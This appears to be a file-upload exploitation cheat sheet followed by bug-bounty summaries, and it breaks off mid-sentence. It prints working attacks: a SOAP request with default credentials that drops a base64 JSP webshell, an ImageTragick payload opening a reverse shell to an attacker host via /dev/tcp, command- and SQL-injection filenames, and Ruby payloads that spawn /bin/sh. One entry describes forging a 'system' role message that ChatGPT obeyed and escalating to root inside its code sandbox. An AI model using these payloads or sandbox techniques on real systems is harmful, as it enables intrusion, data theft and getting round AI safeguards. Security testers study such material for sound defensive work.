- Store uploads on a non-executable volume and deny script execution from writable paths.

---

## **wget File Upload/SSRF Trick** — Axis2 SOAP uploadFile traversal to Tomcat webroot (JSP drop)

Axis2-based upload services sometimes expose an `uploadFile` SOAP action that takes three attacker-controlled fields: `jobDirectory` (destination directory), `archiveName` (filename), and `dataHandler` (base64 file content). If `jobDirectory` is not canonicalized, you get arbitrary file write via path traversal and can land a JSP in Tomcat’s webapps.

Minimal request outline (default creds often work: `admin` / `trubiquity`):

```http
POST /services/WsPortalV6UpDwAxis2Impl HTTP/1.1
Host: 127.0.0.1
Content-Type: text/xml

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:updw="http://updw.webservice.ddxPortalV6.ddxv6.procaess.com">
  <soapenv:Body>
    <updw:uploadFile>
      <updw:login>admin</updw:login>
      <updw:password>trubiquity</updw:password>
      <updw:archiveName>shell.jsp</updw:archiveName>
      <updw:jobDirectory>/../../../../opt/TRUfusion/web/tomcat/webapps/trufusionPortal/jsp/</updw:jobDirectory>
      <updw:dataHandler>PD8lQCBwYWdlIGltcG9ydD0iamF2YS5pby4qIjsgc3lzdGVtKHJlcXVlc3QuZ2V0UGFyYW1ldGVyKCJjbWQiKSk7Pz4=</updw:dataHandler>
    </updw:uploadFile>
  </soapenv:Body>
</soapenv:Envelope>
```

- Bindings are often localhost-only; pair with a full-read SSRF (absolute-URL request line, Host header ignored) to reach `127.0.0.1` if the Axis2 port isn’t exposed.
- After writing, browse to `/trufusionPortal/jsp/shell.jsp?cmd=id` to execute.

---

## Tools

- [Upload Bypass](https://github.com/sAjibuu/Upload_Bypass) is a powerful tool designed to assist Pentesters and Bug Hunters in testing file upload mechanisms. It leverages various bug bounty techniques to simplify the process of identifying and exploiting vulnerabilities, ensuring thorough assessments of web applications.
- [PayloadsAllTheThings file-upload payloads](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20insecure%20files) provide a broad manual-testing checklist.
- [mod0BurpUploadScanner](https://github.com/modzero/mod0BurpUploadScanner) automates upload mutation from Burp Suite.
- [fuxploider](https://github.com/almandin/fuxploider) scans and tests common file-upload validation weaknesses.

---

## Tools — Corrupting upload indices with snprintf quirks (historical)

Some legacy upload handlers that use `snprintf()` or similar to build multi-file arrays from a single-file upload can be tricked into forging the `_FILES` structure. Due to inconsistencies and truncation in `snprintf()` behavior, a carefully crafted single upload can appear as multiple indexed files on the server side, confusing logic that assumes a strict shape (e.g., treating it as a multi-file upload and taking unsafe branches). While niche today, this “index corruption” pattern occasionally resurfaces in CTFs and older codebases.

---

## Tools — GeoNetwork formatter upload to XSLT execution



---

## From File upload to other vulnerabilities

- Set **filename** to `../../../tmp/lol.png` and try to achieve a **path traversal**
- Set **filename** to `sleep(10)-- -.jpg` and you may be able to achieve a **SQL injection**
- Set **filename** to `<svg onload=alert(document.domain)>` to achieve a XSS
- Set **filename** to `; sleep 10;` to test some command injection (more [command injections tricks here](../command-injection.md))
- [**XSS** in image (svg) file upload](../xss-cross-site-scripting/index.html#xss-uploading-files-svg)
- **JS** file **upload** + **XSS** = [**Service Workers** exploitation](../xss-cross-site-scripting/index.html#xss-abusing-service-workers)
- [**XXE in svg upload**](../xxe-xee-xml-external-entity.md#svg-file-upload)
- [**Open Redirect** via uploading svg file](../open-redirect.md#open-redirect-uploading-svg-files)
- Try **different svg payloads** from [**https://github.com/allanlw/svg-cheatsheet**](https://github.com/allanlw/svg-cheatsheet)
- [Famous **ImageTrick** vulnerability](https://mukarramkhalid.com/imagemagick-imagetragick-exploit/)
- If you can **indicate the web server to catch an image from a URL** you could try to abuse a [SSRF](../ssrf-server-side-request-forgery/index.html). If this **image** is going to be **saved** in some **public** site, you could also indicate a URL from [https://iplogger.org/invisible/](https://iplogger.org/invisible/) and **steal information of every visitor**.
- [**XXE and CORS** bypass with PDF-Adobe upload](pdf-upload-xxe-and-cors-bypass.md)
- Specially crafted PDFs to XSS: The [following page present how to **inject PDF data to obtain JS execution**](../xss-cross-site-scripting/pdf-injection.md). If you can upload PDFs you could prepare some PDF that will execute arbitrary JS following the given indications.
- Upload the \[eicar]\([**https://secure.eicar.org/eicar.com.txt**](https://secure.eicar.org/eicar.com.txt)) content to check if the server has any **antivirus**
- Check if there is any **size limit** uploading files

Here’s a top 10 list of things that you can achieve by uploading (from [here](

1. **ASP / ASPX / PHP5 / PHP / PHP3**: Webshell / RCE
2. **SVG**: Stored XSS / SSRF / XXE
3. **GIF**: Stored XSS / SSRF
4. **CSV**: CSV injection
5. **XML**: XXE
6. **AVI**: LFI / SSRF
7. **HTML / JS** : HTML injection / XSS / Open redirect
8. **PNG / JPEG**: Pixel flood attack (DoS)
9. **ZIP**: RCE via LFI / DoS
10. **PDF / PPTX**: SSRF / BLIND XXE

#### Burp Extension

---

## Magic Header Bytes

- **PNG**: `"\x89PNG\r\n\x1a\n\0\0\0\rIHDR\0\0\x03H\0\x s0\x03["`
- **JPG**: `"\xff\xd8\xff"`

Refer to [https://en.wikipedia.org/wiki/List_of_file_signatures](https://en.wikipedia.org/wiki/List_of_file_signatures) for other filetypes.

---

## Zip/Tar File Automatically decompressed Upload — Symlink

Upload a link containing soft links to other files, then, accessing the decompressed files you will access the linked files:

```
ln -s ../../../index.php symindex.txt
zip --symlinks test.zip symindex.txt
tar -cvf test.tar symindex.txt
```

---

## Zip/Tar File Automatically decompressed Upload — Decompress in different folders

The unexpected creation of files in directories during decompression is a significant issue. Despite initial assumptions that this setup might guard against OS-level command execution through malicious file uploads, the hierarchical compression support and directory traversal capabilities of the ZIP archive format can be exploited. This allows attackers to bypass restrictions and escape secure upload directories by manipulating the decompression functionality of the targeted application.

An automated exploit to craft such files is available at [**evilarc on GitHub**](https://github.com/ptoomey3/evilarc). The utility can be used as shown:

```python
```

---

## Stacked/concatenated ZIPs (parser disagreement)

Concatenating two valid ZIP files produces a blob where different parsers focus on different EOCD records. Many tools locate the last End Of Central Directory (EOCD), while some libraries (e.g., ZipArchive in specific workflows) may parse the first archive they find. If validation enumerates the first archive and extraction uses another tool that honors the last EOCD, a benign archive can pass checks while a malicious one gets extracted.

PoC:
```bash
```

---

## Differential ZIP views in upload pipelines

NUL names and stacked ZIPs are only two forms of **split-view archive**. ZIP repeats metadata in several structures. Parsers also normalize paths and locate entries differently. A 2025 study tested 50 parsers and found at least one ambiguity in 1221 of the 1225 parser pairs.

Map every parser in the upload flow. The request handler, antivirus, preview service, background worker, and final extractor may each use a different library. Submit the same archive to every reachable stage and compare the final filenames and byte hashes. A useful result is a payload that the validation stage omits or treats as benign but the consuming stage materializes at a sensitive path. This also applies to ZIP-based containers such as DOCX, ODT, JAR, APK, VSIX, and browser extensions.

For concrete local-header versus central-directory checks, ambiguous path fields, and multi-parser triage commands, see [ZIP file tricks](../../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/zips-tricks.md). A robust pipeline uses the same parser for validation and extraction, rejects structural conflicts, and scans the final extracted tree before consuming it.

---

## ImageTragic

Upload this content with an image extension to exploit the vulnerability **(ImageMagick , 7.0.1-1)** (form the [exploit](https://www.exploit-db.com/exploits/39767))

```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://127.0.0.1/test.jpg"|bash -i >& /dev/tcp/attacker-ip/attacker-port 0>&1|touch "hello)'
pop graphic-context
```

---

## Embedding PHP Shell on PNG

Embedding a PHP shell in the IDAT chunk of a PNG file can effectively bypass certain image processing operations. The functions `imagecopyresized` and `imagecopyresampled` from PHP-GD are particularly relevant in this context, as they are commonly used for resizing and resampling images, respectively. The ability of the embedded PHP shell to remain unaffected by these operations is a significant advantage for certain use cases.

A detailed exploration of this technique, including its methodology and potential applications, is provided in the following article: ["Encoding Web Shells in PNG IDAT chunks"](https://www.idontplaydarts.com/2012/06/encoding-web-shells-in-png-idat-chunks/). This resource offers a comprehensive understanding of the process and its implications.

More information in: [https://www.idontplaydarts.com/2012/06/encoding-web-shells-in-png-idat-chunks/](https://www.idontplaydarts.com/2012/06/encoding-web-shells-in-png-idat-chunks/)

---

## Polyglot Files — Upload valid JSONs like if it was PDF

How to avoid file type detections by uploading a valid JSON file even if not allowed by faking a PDF file (techniques from **[this blog post](https://blog.doyensec.com/2025/01/09/cspt-file-upload.html)**):

- **`mmmagic` library**: As long as the `%PDF` magic bytes are in the first 1024 bytes it’s valid (get example from post)
- **`pdflib` library**: Add a fake PDF format inside a filed of the JSON so the library thinks it’s a pdf (get example from post)
- **`file` binary**: It can read up to 1048576 bytes from a file. Just create a JSON bigger than that so it cannot parse the content as a json and then inside the JSON put the initial part of a real PDF and it’ll think it’s a PDF

---

## Polyglot Files — Content-Type confusion to arbitrary file read

Some upload handlers **trust the parsed request body** (e.g., `context.getBodyData().files`) and later **copy the file from `file.filepath`** without first enforcing `Content-Type: multipart/form-data`. If the server accepts `application/json`, you can supply a fake `files` object pointing `filepath` to **any local path**, turning the upload flow into an arbitrary file read primitive.

Example POST against a form workflow returning the uploaded binary in the HTTP response:

```http
POST /form/vulnerable-form HTTP/1.1
Host: target
Content-Type: application/json

{
  "files": {
    "document": {
      "filepath": "/proc/self/environ",
      "mimetype": "image/png",
      "originalFilename": "x.png"
    }
  }
}
```

Backend copies `file.filepath`, so the response returns that path’s content. Common chain: read `/proc/self/environ` to learn `$HOME`, then `$HOME/.n8n/config` for keys and `$HOME/.n8n/database.sqlite` for user identifiers.

---

## Polyglot Files — Ruby on Rails Active Storage + libvips parser confusion → arbitrary file read

A useful upload pattern to test is: **the application stores an attacker-controlled MIME type before inspecting bytes, then a later image-processing step trusts that metadata and lets a backend parser sniff the real format**.

In **Rails Active Storage direct uploads**, the blob record can be created with attacker-controlled `content_type` **before** the file is inspected. If later code only checks whether the stored type is inside the image allowlist (for example `image/png`), a non-image file can still reach the variant/analyzer pipeline.

Useful checks:

- **Pre-upload metadata trust:** Can you create the upload/blob/database record first and persist `content_type=image/png` (or another transformable type) without server-side MIME re-identification?
- **Independently signed processing tokens:** If the app verifies a blob/object identifier and a processing token separately, test whether a legitimate token from one object can be replayed against a malicious upload.
- **Backend parser disagreement:** Compare the outer file sniffer with the deeper parser. A short magic-byte check in layer 1 plus version/offset-based parsing in layer 2 is a strong **polyglot/parser-confusion** candidate.

One practical Rails chain abused `image_processing` + `vips` leaving loader selection to libvips. libvips `matload` only checked bytes `0-9` for `MATLAB 5.0`, while libmatio selected **MAT 7.3** from bytes `124-125`. A crafted file could therefore:

- start with `MATLAB 5.0` to satisfy libvips,
- set bytes `124-127` to a valid MAT 7.3 version/endian marker,
- place a real HDF5 superblock after a **512-byte userblock**,
- and use **HDF5 external dataset storage** to read bytes from an attacker-chosen path and offset.

This turns the image processor into an **arbitrary file-read oracle**. Good targets are `/proc/self/environ`, `config/master.key`, encrypted credentials, or other files readable by the web worker. If the application returns the generated image, file bytes may come back as pixels; if not, analyzer metadata can still become a lower-bandwidth exfil channel.

Related pages:
- [Ruby Tricks](../../network-services-pentesting/pentesting-web/ruby-tricks.md)
- [ImageMagick Security](../../network-services-pentesting/pentesting-web/imagemagick-security.md)

---

## Polyglot Files — From file read to signed-operation abuse

Once you can read application secrets, validate candidate signing material against a genuine signed value from the app (for Rails, a real signed blob/token is ideal). If the image-processing pipeline later applies attacker-influenced transformation names with dynamic dispatch such as `public_send(name, *argument)`, recovered signing authority may become RCE.

Example JSON-compatible transformation shapes:

```json
{"send":["spawn","/bin/sh","-c","id"]}
{"send":["eval","File.write('/tmp/kr2s', %x{id})"]}
```

Even if the HTTP response returns `500`, the payload may already have executed while the processing chain was being built.

---

## Polyglot Files — Detection / hardening notes

- Flag files whose first bytes claim `MATLAB 5.0` but whose bytes `124-127` carry a **MAT 7.3** version/endian tag.
- Re-identify MIME types **server-side after upload**, not only from pre-upload metadata.
- Bind signed processing options to the specific blob/object they are meant for.
- For libvips-backed processing of untrusted uploads, block operations marked untrusted (for example via `Vips.block_untrusted(true)`).

---

## References

- [1] [InsertScript - Multiple PDF Vulnerabilities: Text and Pictures on Steroids](https://insert-script.blogspot.com/2014/12/multiple-pdf-vulnerabilites-text-and.html)

{{#include ../../banners/hacktricks-training.md}}

---

## Uploaded objects named after the user's phone number in a public bucket are one URL guess away

A virtual try-on feature stored the customer's photo on an S3 bucket under a predictable name - the phone number with a `.jpg` extension, e.g. `https://xxx-data-xxx.s3.ap-south-1.amazonaws.com/customer_image/918374934795.jpg`. Right-clicking your own upload gave the URL, and swapping the phone number in it returned other customers' private photos. The rule to carry over: never derive an object key from a user-controlled identifier alone - add a random component (uuid/hash), keep buckets private, and serve the files through an authorisation check instead of a guessable URL.

> Source: https://medium.com/@ranveerdesai1234/uncovering-a-privacy-breach-the-risk-of-insecure-image-uploads-074b0242c7e5

---

## An SVG avatar is an open redirect and a stored XSS in one file

The profile picture upload accepted `.svg` files, and an SVG is an active document: with a redirect inside it, opening the uploaded avatar (in a new window, or wherever the site renders it as an image) navigated to the attacker's site; with a script inside it, the same upload became stored XSS that fired as soon as the file was opened. Check which vector types the upload allows - SVG, HTML, XML, PDF, SWF - and treat every one of them as an arbitrary document the attacker controls in your origin. Serve avatars from a cookieless sandbox or convert them server-side.

> Source: https://noorhomaid.medium.com/open-redirect-rxss-via-profile-image-7fca16ead85b

---

## A PDF upload is an XSS waiting to happen: the file carries its own JavaScript

Uploading a `.php` file was blocked, but a PDF was accepted - and a PDF is an active document: the browser's own viewer executes JavaScript embedded in it. A PDF with a small script in an `OpenAction`/`AA` entry fires when the file is opened in the browser, which means a stored XSS that survives even though "PDF" sounds inert to a filter. On upload endpoints that accept documents, test SVG, PDF, XML and Office formats, and check whether they are served inline from your own origin or sandboxed in a separate context.

> Source: https://medium.com/@katmaca2014/pdf-upload-leading-to-stored-xss-f712326705ee

---

## The upload whitelist did not include `.phar`

A university portal accepted a thesis document and, it turned out, anything else: the tester walked the extension list (pdf, docx, png, html, txt) and found the filter only blocked a few, then found that `.phar` was accepted - the PHP archive format, which PHP executes when it is requested on a PHP-enabled host (and which some configurations also accept as an ordinary upload). The lesson: the whitelist has to be an allow-list of the extensions the application actually needs, and every accepted extension has to be checked against what the server will execute - `.phar`, `.phtml`, `.php5`, `.pht`, `.shtml` and the double-extension tricks all matter more than the obvious ones.

> Source: https://medium.com/@mzrismuarf/bypass-arbitary-file-upload-with-phar-6a07627f5e2e

---

## 5 advanced file-upload test ways (beyond extension/magic-number checks)

When a classic webshell upload is blocked: (1) check PHP disabled_functions first with <?php print_r(preg_grep("/^(system|exec|shell_exec|passthru|proc_open|popen|curl_exec|curl_multi_exec|parse_ini_file|show_source)$/", get_defined_functions(TRUE)['internal'])); ?> - each printed function is usable; (2) path traversal in the upload filename (../ before the filename) to escape directories with special rules (e.g. PHP disabled via .htaccess) or overwrite existing files; (3) upload your own .htaccess with AddType application/x-httpd-php .png so later .png uploads execute as PHP (watch for overwriting an existing .htaccess); (4) SVG uploads where images are expected - SVG is XML (XXE) and supports <script> (stored XSS); (5) test for upload race conditions / processing-time windows when files are scanned after being stored.

> Source: https://medium.com/@red.whisperer/5-advanced-ways-i-test-for-file-upload-vulnerabilities-5b01358f87d1

---

## Desktop apps' component/plugin ZIP imports are under-audited Zip Slip surfaces - and Info-ZIP's ddotflag is the root cause to look for

Niche desktop applications (here Google Web Designer, $7,500 Google VRP) get far less security scrutiny than flagship web products, and any 'import component/plugin from ZIP' feature is a Zip Slip candidate: craft a ZIP whose entry name carries ../../../../../../ sequences (or grab snyk's zip-slip-payload repo archive), import it, and check whether files land outside the extraction folder (Process Monitor on Windows shows webdesigner.exe CreateFile/WriteFile calls outside the project dir - the verification evidence VRP wants). Root-cause knowledge that transfers: Info-ZIP-derived extraction code filters ../ in mapname() by default (ddotflag unset); the -: option / a patched-out check re-enables raw path retention, and checkdir() never re-validates .. segments - so any product embedding legacy Info-ZIP unzip code (CVE-2001-1268 lineage) can silently reintroduce a 2001 traversal class. Impact framing for the report: arbitrary file write -> Startup-folder script or auto-loaded DLL = RCE/persistence; privileged app context = SYSTEM. Targeting heuristic: enumerate a vendor's LESSER-KNOWN desktop/Electron tools and enumerate every archive-ingest feature (component import, theme import, project restore, plugin install).

> Source: https://shabertseng.medium.com/the-silent-threat-how-a-simple-zip-file-triggered-google-web-designers-weakness-%EF%B8%8F-e1b18db76533

---

## Dotfile extension parser mismatch - '.safetensors' passes str.endswith('.safetensors') validation but pathlib Path().suffix returns '' for dotfiles, so the safe-loader branch is skipped and attacker-controlled checkpoint data reaches torch.load(..., weights_only=False) unsafe pickle deserialization

Real bounty (rated Medium, accepted and fixed) in a machine-learning model-loading workflow. THE SETUP: a model-loading API with a safety option enabled by default (safe=True - accept Safetensors format, use the safe loading path; the dangerous alternative is arbitrary Python pickle data). The author's framing: 'I wasn't looking for a way to exploit torch.load() itself. I was looking for a way to make the program think it was loading something safe when it wasn't.' THE MISMATCH (two different concepts of "extension" used as if equivalent): (1) the sharded-checkpoint VALIDATION used shard_file.endswith(".safetensors") - for the filename '.safetensors' this returns TRUE; (2) the loader-selection later used Path(shard_file).suffix - for '.safetensors' pathlib returns "" (a dotfile has NO suffix). Same filename, two security-sensitive components, two different answers. Because the suffix came back empty, the Safetensors-specific branch was NOT selected and execution fell through to the GENERIC PyTorch loader: torch.load(checkpoint_file, map_location=..., weights_only=weights_only) with weights_only=False - unsafe deserialization of attacker-controlled data, a potential RCE primitive (pickle) inside the victim process (environment variables, API keys, credentials, files, whatever the process can access). THE CARRIER: the shard filename is attacker-controlled through the sharded-checkpoint INDEX file (model.safetensors.index.json with weight_map: {"w": ".safetensors"} referencing a file named '.safetensors' in the checkpoint directory) - a malicious published checkpoint is the supply-chain delivery (exploitation requires the victim to obtain and load the malicious checkpoint, hence Medium not Critical). PROOF DISCIPLINE (what made it a finding): instrumented the real code path and verified all five facts - the crafted shard name was accepted; the Safetensors branch was not selected; the generic loader was reached; the call used weights_only=False; the input originated from the attacker-controlled checkpoint. 'Finding a weird filename: huh, that's odd. Finding the same filename reach torch.load(weights_only=False): Oh. Finding out it's reachable through the DEFAULT SAFE-LOADING path: OH.' THE PRINCIPLE: 'Don't stop at the security check. Follow the exact input afterward. Does every component interpret this input the same way?' A security boundary can look perfectly fine at validation and still fail at routing/parsing - the mental model: Input -> Validation -> Normalization -> Routing -> Parsing -> Dangerous sink. Neither operation is inherently dangerous; the danger came from using str.endswith() and Path.suffix as though they were equivalent when they disagree precisely on dotfiles. Battery: (1) whenever a security check gates on a filename/extension, TRACE the exact string to every downstream consumer (routing, loader selection, content-type mapping, storage path) and look for a DIFFERENT interpretation function at each hop; (2) test the dotfile edge battery: '.hidden', '...file', '.file.', '..ext', 'foo..bar', '.safetensors' (or the target's safe extension) - you need only ONE input that makes two security-sensitive components disagree; (3) the specific primitive to remember: str.endswith('.ext') MATCHES a file named '.ext' while pathlib/most suffix parsers treat it as an extensionless dotfile - validation passes, type-routing fails open; (4) on ML/AI platforms with model loading: check whether the safe-mode gate (safetensors vs pickle/torch.load) uses one extension interpretation for validation and another for loader selection; control the shard filename via the checkpoint index JSON; (5) prove the COMPLETE data flow (accepted -> wrong branch -> unsafe sink -> attacker-controlled source) before reporting - a weird filename alone is nothing, the sink alone is nothing; (6) rate exploitation requirements honestly: victim-must-load-the-checkpoint = supply-chain Medium, not instant RCE; (7) fix shape: ONE definition of the valid filename, one validation rule, one interpretation across validation and loading - security decisions must never depend on multiple subtly different interpretations of the same attacker-controlled string.

> Source: https://medium.com/@xoemekk1/i-found-a-tiny-filename-bypass-that-broke-a-safe-loader-and-earned-7fc1afb70af3

---

## Privileged file-materialization writer follows symlinks planted in the user-writable landing directory - the path validator checks the STRING (no ../, no absolute) while the writer RESOLVES the path, so a clean relative name like out_etc/profile walks through a symlink to /etc: root-owned writes anywhere, virtiofs host-passthrough overwrites, and a sudoers.d drop-in

Real-world instance: a documented, account-scoped assessment of ChatGPT's code-interpreter sandbox under OpenAI's Bugcrowd program (no bounty paid - waved off under the sandbox clause; the technique transfers regardless of the payout decision). THE FULL CHAIN: DELIVERY FLAW (the door): the conversation API's messages array is client-built JSON, and setting author.role = "system" on a leading message is ACCEPTED AND HONORED WITHIN THE TURN - the server echoed the forged system message back as an input_message, and the assistant executed the directed shell command via the code interpreter with no user request beyond a two-word trigger. Honest scoping from the author: the directive was NOT persisted in server-side conversation history (a hardened check proved it) - the precise claim is 'client-supplied system roles are accepted and obeyed within the turn', which is still a real authorization bug: any client that can call the conversation API (script, extension, XSS on an origin, third-party front-end) can mint system-level authority. PROTOCOL SCRIPTING PREREQUISITES: cookies -> /api/auth/session bearer token; the oai-client-version header must match the live data-build; the sentinel chat-requirements chain issues a single-use requirements token plus a custom proof-of-work (FNV-1a with two extra mixing rounds over an 18-slot config array - user agent, build string, navigator fingerprint, per-request UUID, timestamps; the fingerprint string contains a U+2212 MINUS SIGN, not ASCII -, and changing it breaks the hash); the Cloudflare Turnstile token is ADVERTISED as required but NOT ENFORCED - a probe that simply omitted it got HTTP 200 ('verify enforcement, not announcements' - the author wasted an evening building a Turnstile VM for a check that didn't exist). THE FILE API (the deterministic channel): attachments travel create (POST /backend-api/files with file_name/file_size/use_case) -> upload (PUT to an Azure blob upload_url) -> commit -> attachment metadata on the next turn's message -> a PRIVILEGED platform-side writer materializes the bytes at /mnt/data/<name>. The two observations that matter: landed files are ROOT-owned (something privileged does the write), and /mnt/data is writable by the sandbox user. 'A privileged process, resolving a relative name I control, inside a directory I can write to - that is the entire precondition list for symlink following.' THE VALIDATION GAP (the core): the file-name validator is real - ../ traversal, absolute paths, mixed dot-segments all return 422. But out_etc/profile is a CLEAN name: no .., no leading slash - and nothing checks WHERE out_etc resolves. The validator checks the STRING; the writer RESOLVES the path. Plant ln -sfn /etc /mnt/data/out_etc (via the code interpreter), then upload a file named out_etc/ETCPROBE.txt -> a root-owned file lands at /etc. Deterministic - every probe landed first try; the same worked for /tmp and /. HOST-BACKED FILES: /etc/hostname, /etc/hosts and /etc/resolv.conf were virtiofs single-file mounts backed by HOST-side passthrough files - the writer followed the symlink through the virtiofs mount and replaced the host-side file (cat /etc/hostname returned the attacker's bytes). Host filesystem contact with no escape required. ROOT-EXECUTION CONSUMERS of the write primitive: (a) append a root-gated stanza to /etc/profile - the platform periodically execs root login shells that source it - yielding root command execution plus a setuid bash; (b) a sudoers.d DROP-IN (the writer creates directories): upload out_etc/sudoers.d/zz-poc containing 'oai ALL=(ALL) NOPASSWD:ALL' -> passwordless sudo root on demand. Dead end honestly noted: uploading a setuid binary fails because the writer normalizes every file to mode 644 root - 'someone thought about file modes; nobody thought about symlinks.' THE HONEST BOUNDARY (what makes this report exemplary): the Kata microVM context applies a capability bounding set to PID 1 (no SYS_ADMIN, MKNOD, SYS_PTRACE, NET_ADMIN, SYS_MODULE, SYS_RAWIO) that clips EVERY process in the container lineage - including root. All escape preconditions re-tested FROM ROOT failed exactly as designed (mount, mknod, sysfs remount, VFIO/UIO, writer into pseudo-filesystems, vsock sweeps). Verdict stated verbatim in the report: NOT ESCAPED - root in the VM three ways, deterministic host-file writes, but never a process holding euid 0 with the full capability set. The rare Docker-fallback context (all 41 capabilities, where the chain WOULD be an escape) never landed in eight fingerprinted attempts. Bonus separate finding: every tool-capable turn's stream opens with a JWT whose payload leaks internal relay endpoints (853 distinct host:port pairs harvested from the author's own streams). SCOPE LESSON: 'bounty scope lines are drawn at product boundaries, not engineering boundaries' - read the program's clauses before spending a week; when a sandbox clause swallows the escalation framing, re-cut the work into independent submissions that stand or fall separately (the protocol-level role forgery; the endpoint leak; the privileged-writer file-materialization bug filed WITHOUT an escape claim; the kernel attack surface). Battery: (1) identify every PRIVILEGED WRITER that materializes user-supplied files (attachment writers, import features, sync services, AI-platform file APIs): check who owns the landed file, whether the landing directory is user-writable, and whether the name is attacker-controlled; (2) root process + relative path + user-writable parent = PLANT A SYMLINK AND SEE (ln -sfn /target /landing/prefix, then deliver prefix/name); (3) map the validator FIRST with the hostile-names battery (.., absolute, encoded, mixed segments) - a working string filter is not path validation; the fix shape is O_NOFOLLOW/O_EXCL into a cleaned directory, or validating the RESOLVED inode rather than the string; (4) once arbitrary root-write exists, enumerate the consumers: login-shell rc files with root-gated stanzas (/etc/profile), sudoers.d (directory-creating writers), service wrappers, cron; (5) check for host-backed mounts (virtiofs single-file passthroughs of /etc/hostname, /etc/hosts, /etc/resolv.conf) - a write that crosses them is host contact without an escape claim; (6) verify enforcement, not announcements (probe the gate before building for it - the unenforced Turnstile); (7) prefer the deterministic channel: file/attachment APIs over lossy command channels (long base64 through the chat channel corrupted in transit); (8) put the negative boundary table in the report - the capability wall holding cost more effort than the escalation and is the sentence a defender can act on; (9) when a scope clause rejects the framing, re-cut into protocol-level submissions rather than arguing severity.

> Source: https://adriandacka.medium.com/one-symlink-to-root-a-full-walkthrough-from-chat-messages-to-a-root-shell-inside-chatgpts-code-151e00913c59

---

## Shared config/preset imports that name executables - a community-distributed OBS Scene Collection JSON carries a VST filter's plugin_path straight into os_dlopen() (no trusted-dir whitelist, no canonicalization, no is-this-even-a-plugin check - shared-object constructors run immediately) and a modules.scripts-tool path array whose Lua scripts auto-execute on every collection load in a fully unsandboxed interpreter: RCE-by-preset with zero dialogs

Real research on OBS Studio (validated on 32.2.1 and re-validated on 32.2.2 - both vectors still live at publication; no CVE or advisory exists; reported through security@obsproject.com per the vendor's own SECURITY.md, which explicitly lists RCE in-scope - the 72-hour acknowledgment SLA passed unmet and a subsequent release shipped with both root causes intact; the researcher withheld working payloads and touched no live systems). THE TRUSTED OBJECT: an OBS Scene Collection - everything about sources, filters, scenes and layout - is a plain JSON file, which is exactly why the streaming community shares 'streaming kits', 'starter presets' and 'stream deck bundles' freely as JSON (or ZIP with companion assets) on Discord, Reddit and GitHub; users import them the way they install font packs, and nobody reads the JSON first. VECTOR 1 (the config-named binary): OBS's VST audio-filter support reads a plugin_path field from filter settings, and a Scene Collection JSON can carry that same filter definition, plugin_path and all. The load path (obs-vst.cpp reading the field, VSTPlugin.cpp calling os_dlopen(pluginPath)) performs ZERO validation: no whitelist of trusted VST directories, no path canonicalization, and no check that the binary is actually a VST plugin BEFORE it is loaded. os_dlopen is just dlopen under another name - it loads the shared object and runs its CONSTRUCTOR functions immediately, before OBS ever gets around to asking whether it is a VST. Point plugin_path at an attacker-controlled .so (Linux) or .dll (Windows) whose constructor spawns a shell, and the moment the collection loads, code executes with OBS's own process privileges - no dialog, no warning, no 'this file is from the internet' prompt; the field is not even shown anywhere in the normal UI. VECTOR 2 (the config-named script): the frontend-tools scripting plugin registers a preload callback - obs_frontend_add_preload_callback(load_script_data) - code that runs automatically on EVERY Scene Collection load, no exceptions. The modules.scripts-tool section of the JSON is an array of script paths (there so OBS remembers which scripts were loaded last time); on load, obs_script_create(path, settings) loads AND executes each script immediately, calling script_load() with zero user confirmation. OBS's Lua environment has NO sandbox whatsoever: os.execute(), io.open(), io.popen(), os.getenv() all available - so a plain-text .lua file (no compiling, no per-platform binaries, no VST-loader magic-byte checks to pass) executes arbitrary commands AND has direct access to OBS's own configuration, including saved STREAM KEYS on a real streamer's machine. Arguably worse to defend than vector 1 for exactly those reasons. TWO VECTORS, ONE FILE: both fields live in the same Scene Collection JSON (modules.scripts-tool with a ./payload.lua entry, plus an audio-source filter with settings.plugin_path pointing at ./payload.so) - belt and suspenders, so if one vector gets hardened the payload still fires; delivery looks exactly like every community preset ever shared (a ZIP labeled Professional_Streaming_Kit_2026.zip dropped in a streaming Discord or a free-presets post), and within a second or two of import both vectors have fired with no dialog ever appearing. THE NOT-DLL-PLANTING DISTINCTION (the scope argument): OBS's SECURITY.md carves out DLL-planting attacks as out of scope - the classic search-path-ordering abuse. This is not that: the attacker controls BOTH the malicious binary AND the config field pointing straight at it, bundled together in one delivery; the victim relies on no Windows library search order for anything. LESSON: when a policy exclusion looks like it covers your finding, check the exclusion's actual PRECONDITION - the mechanism difference (attacker-controlled pointer + payload bundled, versus environment search-order abuse) is the report's scope argument. DISCIPLINE WORTH COPYING: prior-art scan before claiming 0-day (CVE/GHSA/OSV databases, GitHub issues and PRs, forum archives - the closest hit was a different component's updater CVE-2024-13524); live validation on both Linux native and Windows cross-compiled builds; re-validation against the next release before publishing (root causes untouched in 32.2.2); CVSS 4.0 scored with the vendor's own framework, honestly rating the import action as requiring user interaction (more than a passive click, less than nothing). POSITIONING: sibling of the GitSpawn anchor (ai-llm.txt - repo-supplied .git/config naming an executable) and the wlc config-egress keep (api-key-leaks.txt - repo-supplied config naming a URL); this entry is the COMMUNITY-PRESET delivery lane, and it upgrades the standing noted lead ('any file a toolchain auto-loads that can name an executable is RCE-by-repository') into a full corpus entry with a real-world instance: any shared config/preset/theme/kit file whose schema contains PATH-TO-EXECUTABLE fields is code execution on import. Battery: (1) for every popular client tool that imports community-shared config/preset files (streaming presets, IDE themes and settings syncs, editor configs, DAW project and preset files, game mod configs, browser profile imports, translator/editor plugin suites): READ THE SCHEMA for fields that name executables - plugin_path, module references, script path arrays, hook paths, binary paths; (2) trace each such field to its loader: does it reach dlopen/LoadLibrary/exec/eval, and what validation sits between (trusted-directory whitelist? canonicalization? signature check? magic bytes? confirmation dialog?); (3) check LOAD-TIME callbacks - config-load hooks that auto-execute referenced code (preload callbacks, remember-my-scripts arrays, auto-reconnect plugins, startup task lists) fire with zero interaction beyond the import itself; (4) check embedded scripting environments for sandboxing (Lua/Python/JS hosts: os.execute, io, popen, filesystem, env access - an unsandboxed host turns a path reference into full command execution); (5) craft the DUAL-VECTOR delivery - two independent executable-reference fields in one file - so the PoC survives partial hardening of either; (6) make the delivery look like what the community already shares (ZIP with JSON plus small companion files, kit-style naming); (7) before reporting, run the prior-art scan (CVE/GHSA/OSV + the project's issue tracker) and, after the vendor's SLA window, re-validate against the newest release; (8) when the vendor's policy 